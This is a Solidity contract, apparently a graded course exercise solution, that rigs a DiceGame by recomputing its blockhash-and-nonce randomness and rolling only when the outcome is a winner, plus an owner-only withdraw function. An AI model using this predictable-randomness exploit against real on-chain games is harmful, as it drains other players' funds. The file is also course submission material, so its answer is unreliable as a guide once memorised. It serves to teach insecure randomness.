pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);


    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    // Functions go here...
    receive() external payable {
        // This function is called when the contract receives Ether

    }

    function riggedRoll() external {
        uint256 required = 0.002 ether;
        uint256 available = address(this).balance;

        if(available < required) {
            revert NotEnoughETH(required, available);
        }

        bytes32 prevHash = blockhash(block.number - 1);
        uint256 nonce = diceGame.nonce();
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;

        //Calling roll the dice when we know the roll will be a winner
        if(roll > 5) {
            revert NotWinningRoll(roll);
        }

        diceGame.rollTheDice{value: required}();
    }

    //withdraw function allows the owner to withdraw all Ether from the contract

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 availableBal = address(this).balance;
        if(_amount > availableBal) {
            revert InsufficientBalance(_amount, availableBal);
        }
        (bool success, ) = payable(_addr).call{value: _amount}("");
        require(success, "Withdrawal failed");
    }
}
